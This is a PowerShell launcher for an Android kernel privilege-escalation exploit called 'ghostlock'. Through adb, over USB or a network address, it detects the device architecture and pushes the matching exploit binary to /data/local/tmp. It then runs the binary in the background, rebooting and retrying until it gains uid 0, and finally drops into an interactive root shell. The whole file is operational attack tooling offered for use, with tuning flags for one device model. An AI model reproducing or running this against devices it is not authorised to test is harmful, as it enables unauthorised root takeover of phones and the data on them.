param(
  [string]$Address = "",
  [int]$Tries = 0
)

$ExploitName = "ghostlock"
$ExploitName64 = "ghostlock64"
$ExploitNameC = "ghostlock64c"
$RemoteDir = "/data/local/tmp"
$Remote = "$RemoteDir/$ExploitName"
$Log = "$RemoteDir/ghostlock.log"
$IsRooted = "$Remote --client id"
$HasFailed = "grep -aqE 'reboot the device|did not solve|no profile|holding the reclaim|cannot open|cannot prepare|cannot fork|stamp methods tried' $Log"
$IsExhausted = "grep -aqE 'stamp methods tried' $Log"
$RootShell = "if command -v su >/dev/null 2>&1; then exec su; fi; exec $Remote --shell"
$DefaultTries = 16
$RootTimeout = 120
$Settle = 5

$ErrorActionPreference = "Continue"

function Say($text) { Write-Host "[*] $text" }
function Ok($text) { Write-Host "[+] $text" }
function Bad($text) { Write-Host "[-] $text" }
$Here = Split-Path -Parent $MyInvocation.MyCommand.Path
if ($Address -match '^\d+$') {
  if ($Tries -le 0) { $Tries = [int]$Address }
  $Address = ""
}
if ($Tries -le 0) { $Tries = $DefaultTries }
if (-not $Address -and $env:GL_TARGET) { $Address = $env:GL_TARGET }

if ($Address) {
  if ($Address -notmatch ":") { $Address = "${Address}:5555" }
  $env:ANDROID_SERIAL = $Address
}

$Adb = $env:ADB
if (-not $Adb) {
  $bundled = Join-Path $Here "bin\windows\adb.exe"
  if (Test-Path $bundled) { $Adb = $bundled }
  elseif (Get-Command adb -CommandType Application -ErrorAction SilentlyContinue) { $Adb = "adb" }
}
$AdbOk = $false
if ($Adb) {
  try { & $Adb version *> $null; $AdbOk = ($LASTEXITCODE -eq 0) } catch { $AdbOk = $false }
}
if (-not $AdbOk) {
  Bad "no adb, install platform-tools or set ADB to adb.exe"
  exit 1
}

function Find-Binary([string]$Name) {
  foreach ($candidate in @((Join-Path $Here "bin\$Name"), (Join-Path $Here "build\$Name"), (Join-Path $Here $Name))) {
    if (Test-Path $candidate -PathType Leaf) { return $candidate }
  }
  return $null
}

$Bin = $env:EXPLOIT
if (-not $Bin) {
  $Bin = Find-Binary $ExploitName
  if (-not $Bin) { $Bin = Find-Binary $ExploitName64 }
}
if (-not $Bin) {
  Bad "no $ExploitName, build it first or set EXPLOIT to its path"
  exit 1
}

function Pick-Binary {
  if ($env:EXPLOIT) { return }
  $machine = (Adb shell uname -m) -join "" -replace "\s", ""
  $abi = (Adb shell getprop ro.product.cpu.abi) -join "" -replace "\s", ""
  if ($machine -match "^(aarch64|arm64|armv8)") { $want = $ExploitNameC }
  elseif ($machine -match "^armv[567]") { $want = $ExploitName }
  elseif ($abi -like "arm64*") { $want = $ExploitNameC }
  elseif ($abi -like "armeabi*") { $want = $ExploitName }
  else {
    if (-not $machine) { $machine = "none" }
    if (-not $abi) { $abi = "none" }
    Bad "unknown kernel $machine and abi $abi, keeping $(Split-Path $Bin -Leaf)"
    return
  }
  $label = if ($machine) { $machine } else { $abi }
  $picked = Find-Binary $want
  if ((-not $picked) -and ($want -eq $ExploitNameC)) {
    $picked = Find-Binary $ExploitName64
  }
  if (-not $picked) {
    Bad "no $want for kernel $label, build it first"
    exit 1
  }
  if ($picked -ne $Bin) { Say "kernel $label, using $(Split-Path $picked -Leaf)" }
  $script:Bin = $picked
}

function Adb { & $Adb @args 2>$null }

function Adb-State { (Adb get-state) -replace "`r", "" }

function Adb-Connect {
  if ($env:ANDROID_SERIAL -match ":\d+$") {
    Adb disconnect $env:ANDROID_SERIAL | Out-Null
    Adb connect $env:ANDROID_SERIAL | Out-Null
  }
}

function Wait-Online {
  $r = 0
  while ((Adb-State) -ne "device") {
    if ($r % 5 -eq 0) { Adb-Connect }
    $r++
    Start-Sleep 2
  }
}

function Wait-Boot {
  Wait-Online
  for ($n = 0; $n -lt 120; $n++) {
    if ((Adb-State) -ne "device") { Wait-Online }
    if (((Adb shell getprop sys.boot_completed) -replace "`r", "") -eq "1") { break }
    Start-Sleep 2
  }
  Start-Sleep $Settle
}

function Rooted {
  return ((Adb shell $IsRooted) -join "`n") -match "uid=0\("
}

Say "identifying the device"
for ($n = 0; $n -lt 15 -and (Adb-State) -ne "device"; $n++) {
  Adb-Connect
  Start-Sleep 2
}

$device = (Adb shell getprop ro.product.device) -replace "`r", ""
if (-not $device) { Bad "no device reachable"; exit 1 }
$GlEnv = ""
if ($device -eq "cheyne") {
  $GlEnv = "GHOSTLOCK_STAMP_SYNC=1 GHOSTLOCK_STAMP_SWEEP_FAST=1 GHOSTLOCK_RECLAIM_LIFO=1 "
}
Pick-Binary
Adb push $Bin $Remote | Out-Null
if ($LASTEXITCODE -ne 0) { Bad "cannot copy the exploit to $device"; exit 1 }
Adb shell "chmod 755 $Remote" | Out-Null
$supported = ((Adb shell "$Remote --check 2>&1") -join "`n") -replace "`r", ""
if ($supported -notmatch "supported") {
  $alt = Find-Binary $ExploitName64
  if ($alt -and ($alt -ne $Bin)) {
    Bad "$(Split-Path $Bin -Leaf) will not run here, falling back to $(Split-Path $alt -Leaf)"
    $script:Bin = $alt
    $env:EXPLOIT = $alt
    Adb push $Bin $Remote | Out-Null
    Adb shell "chmod 755 $Remote" | Out-Null
    $supported = ((Adb shell "$Remote --check 2>&1") -join "`n") -replace "`r", ""
  }
}
if ($supported -notmatch "supported") {
  if ($supported) { Write-Host $supported }
  Bad "$device is not supported by $(Split-Path $Bin -Leaf)"
  exit 1
}
Write-Host $supported

if (Rooted) {
  Ok "already rooted"
  Say "root shell, type exit to leave"
  & $Adb shell -t $RootShell
  exit $LASTEXITCODE
}

for ($i = 1; $i -le $Tries; $i++) {
  Say "attempt $i of $Tries"

  if ((Adb-State) -eq "device") {
    Adb reboot | Out-Null
    for ($w = 0; $w -lt 30 -and (Adb-State) -eq "device"; $w++) { Start-Sleep 1 }
  }
  Wait-Boot
  Ok "booted"
  Say "settling ${Settle}s"

  Pick-Binary
  Adb push $Bin $Remote | Out-Null
  if ($LASTEXITCODE -ne 0) { Bad "push failed"; continue }
  Adb shell "chmod 755 $Remote" | Out-Null

  Adb shell "rm -f $Log; (nohup env $GlEnv$Remote --no-shell >$Log 2>&1 &); sleep 1" | Out-Null
  $tail = Start-Process -FilePath $Adb -ArgumentList @("shell", "sleep 1; tail -f -n +1 $Log") -NoNewWindow -PassThru

  $result = "timeout"
  $downs = 0
  for ($waited = 0; $waited -lt $RootTimeout; $waited += 2) {
    Start-Sleep 2
    if ((Adb-State) -ne "device") {
      $downs++
      if ($downs -ge 3) { $result = "offline"; break }
      continue
    }
    $downs = 0
    if (Rooted) { $result = "rooted"; break }
    Adb shell $HasFailed | Out-Null
    if ($LASTEXITCODE -eq 0) { $result = "failed"; break }
  }
  if ($tail -and -not $tail.HasExited) { Stop-Process -Id $tail.Id -Force -ErrorAction SilentlyContinue }

  if ($result -eq "rooted") {
    Say "root shell, type exit to leave"
    & $Adb shell -t $RootShell
    exit $LASTEXITCODE
  }

  Adb shell $IsExhausted | Out-Null
  if ($LASTEXITCODE -eq 0) {
    Bad "every stamp method has been tried, none covered the waiter"
    exit 1
  }

  switch ($result) {
    "failed" { Bad "the exploit gave up this boot" }
    "offline" { Bad "the device went offline" }
    default { Bad "lost the race this boot" }
  }
}

Bad "no attempt succeeded in $Tries tries"
exit 1
